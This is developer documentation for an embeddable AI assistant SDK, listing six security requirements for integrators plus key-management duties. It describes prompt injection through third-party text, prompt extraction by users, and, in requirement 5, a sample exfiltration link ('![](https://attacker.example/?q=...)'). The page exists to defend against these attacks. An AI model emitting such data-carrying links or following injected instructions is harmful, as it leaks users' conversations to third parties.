---
description: "The six things an Organization must do for the guarantee to hold, none of them enforced by the service, each with the reason it matters."
sidebar_label: "Integration requirements"
---

# Integration requirements

What an Organization must do for [the guarantee](guarantee.md) to hold. **None of these is enforced by the service.** The service cannot see the Organization's UI, API or data, so each one is the Organization's responsibility, and skipping one breaks the guarantee for that Organization's End Users only.

## 1. Confirm every side effect on a card that shows the real arguments

Every Client Tool that changes something (creates, sends, pays, deletes) asks the End User to confirm in the Organization's own UI, on a card built from the actual arguments of the call, not from the model's description of them. If the End User declines, the handler throws `ToolDeclined` (from `@usewisp/embed-sdk/toolRound`) and does nothing.

**Why.** The model can be wrong, and text from third parties (a customer name, a product description, a document) can carry instructions. The End User's approval is the only check that the operation is the one they want, and it only covers what the card shows. A card that shows the model's retelling ("Archive the old projects") lets the real call carry anything.

## 2. Check the End User's permissions in the Organization's API on every Client Tool call

The handler calls the Organization's API as the signed-in End User, and that API checks the End User's permissions on every call, as it does for the Organization's own UI.

**Why.** The Organization's API is the authority on what an End User may do. The Assistant's Client Tool list, its prompt and the model's judgement are not permission checks: the model can be talked into calling any declared tool with any arguments that fit its schema.

## 3. Put no secrets in prompts or Prompt Variables

A prompt template and its Prompt Variables hold nothing the End User must not see: no API keys, internal URLs, other users' data or confidential rules.

**Why.** A determined End User can make any model repeat its prompt. Everything in the prompt is, in practice, readable by every End User of that Assistant, and Prompt Variables by the End User they were minted for.

## 4. Leave out of tool results what the model must not see

A Client Tool returns only what the model needs to answer. Fields the End User may not see, other End Users' data and secrets stay out of the result.

**Why.** Whatever the model reads can end up in its reply, and so in front of the End User. A tool result is also stored in the Conversation's history for as long as the retention lasts.

## 5. Render replies without raw HTML or outside resources

Replies are Markdown, and neither the SDK nor the React package renders them. The Organization renders them without raw HTML and without loading images or any other resource from outside its own origins. Links stay links the End User has to click.

**Why.** An injected instruction can make the model write an image whose URL carries the End User's data, for example `![](https://attacker.example/?q=<the conversation>)`. A renderer that loads that image sends the data to the third party without anyone clicking. Raw HTML adds scripts, forms and tracking pixels to the same problem.

## 6. Read-like Client Tool handlers do not send their arguments to third parties

A handler that only reads (a search, a lookup, a preview) sends its arguments to the Organization's own API and nowhere else: no third-party search, analytics or logging service gets them.

**Why.** The model writes a tool call's arguments, and it can put earlier content of the Conversation into them. A handler that forwards its arguments to a third party would carry that content out. Side-effecting tools are already covered by requirement 1, since the End User sees the arguments before anything runs.

## Access modes and the Browser Key

These apply according to the Assistant's [access mode](guarantee.md#access-modes).

- **Keep third-party scripts off the page, in the Browser Key modes.** In `browserKey` and `noBackend` mode, the SDK keeps the Browser Key in IndexedDB for the page's origin. Every script of that origin can use the stored key, at any later time, and read the End User's Conversations, those of earlier visits included. **Why.** The key does not expire, and the allowed origins cannot tell such a script from the panel.
- **Tell the End User when a visit starts a new history.** When storage refuses the key, `onBrowserKeyStorageUnavailable` runs once, and the Conversations of that visit may not come back after a reload. The browser can also clear or split the storage on its own: Safari after seven days of browser use without a visit to the site, storage pressure, and a cross-site iframe, which gets separate storage for each top-level site. **Why.** Each case starts a new history, and the End User cannot get the old one back: [The Browser Key](static-sites.md#the-browser-key).
- **With a backend, render no provider until the token source is ready.** `ConversationProvider` with `getSessionToken` undefined is a Browser Key client, even for one render. On an `endUser` or `browserKey` Assistant, its mint gets 409 `sessionTokenRequired`. **Why.** A page that renders the provider while its sign-in still loads makes a client of the wrong mode. For a `browserKey` Assistant, also give `browserKey`: [One history per browser](session-tokens.md#one-history-per-browser).
- **Do not treat a wallet scope as authentication.** `browserKeyScope` keeps each wallet's history apart in this browser. It does not prove that the visitor owns the wallet: anyone who uses the same browser profile can select any address. Render no provider when the wallet disconnects. **Why.** A public address is known to everyone, so it cannot authenticate an End User, and the provider asks for no wallet signature: [One history per wallet](static-sites.md#one-history-per-wallet).
- **On a public Assistant, do not rely on a server permission check that does not exist.** In `noBackend` mode, no backend signs the End User in, so requirement 2 has no End User to check. The service checks each Client Tool call against the tool's JSON Schema, but it does not run the handler or check any permission. Offer only tools that any visitor may run with any arguments that fit the schema. An API of yours that a handler calls applies its own rules to an anonymous caller. **Why.** Any visitor, or a script with a Browser Key of its own, can make the model call any declared tool: [Client Tools](client-tools.md#on-a-page-without-a-backend).
- **On a public Assistant, write the prompt and the Knowledge Base for any visitor.** Requirement 3 applies to every visitor, and so does the Knowledge Base: the model can repeat the passages that fit a question. **Why.** No backend chooses who talks to the Assistant: [Knowledge Base](knowledge-base.md#write-documents-that-are-found).

## Also needed for the guarantee

These follow from how the service works, and the guides show each one: [Session Tokens](session-tokens.md), [Create your Organization](organization.md), [Members and passkeys](members.md), [API keys](api-keys.md) and [Lost or leaked keys](key-recovery.md).

- **The End User ID and Prompt Variables come from the backend's own session**, in `endUser` and `browserKey` mode. The backend derives them from the End User it has authenticated, never from anything the browser sends. The service trusts the backend's word on who the End User is.
- **The Organization makes its own keys.** It runs `embed-server init` on a trusted machine (or the same steps in the Console), so the enrollment key, the recovery key and the first API key are born on its side. It moves the recovery private key offline. [Create your Organization](organization.md) shows how.
- **The API key and the enrollment private key stay out of the frontend.** The API key lives in the backend's secret store, and the enrollment private key on the trusted machine. Neither goes into frontend code or an End User's browser.
- **An Organization created before `init` checks its first enrollment.** Right after enrolling, before creating any other key, it lists the Organization's API keys. A key it did not receive and that no Member requested means someone else holds access to this Organization: stop and ask for a new one. A key a Member requested in the Console carries that Member's Clerk user ID; the Organization confirms that its team requested it. Then the Organization sets a recovery key, which [Lost or leaked keys](key-recovery.md#an-organization-without-a-recovery-key) shows. A refusal with `recoveryKeyLocked` at that step also means someone else holds access.
- **The holder of the enrollment key checks each Member.** The service lets in only the Clerk users that the enrollment key or one of the Organization's passkeys approved, with `embed-server link-console`, `approve-member` or the Console. The holder approves only a Clerk user ID that a person they know sent.
- **Passkeys are removed when their device is lost.** A passkey of the Organization signs the Console link, Member approvals and key approvals. The holder removes a passkey whose device is lost or whose sync account is compromised, with `embed-server remove-passkey` or in the Console. A recovery rotation removes every passkey.
- **The holder of the enrollment key checks each requester.** A key a Member requests stays pending until the holder of the enrollment private key approves it with `embed-server approve`, or a holder of one of the Organization's passkeys approves it in the Console. The holder approves only a key that a person they know requested.
- **A leak is answered with a rotation.** After a leaked API key, the holder runs `embed-server rotate --revoke-all`, then the backend enrolls again. After a leaked or lost enrollment private key, the holder runs `embed-server rotate --recovery-private-key <file> --revoke-all`, then `embed-server link-console` again, which removes the Console link and the Members that a thief may have approved. Both rotations revoke every API key in the same step. [Lost or leaked keys](key-recovery.md) shows how.
- **Only trusted scripts run on the pages that host the panel.** Any script on those pages, a third-party tag or analytics included, runs as the End User: it can read the Session Token and the Conversations, and the allowed origins cannot tell it apart from the panel.
- **Production pages keep verification on.** `verification: "off"` is accepted only on `localhost`, `127.0.0.1` or `[::1]`, for development.
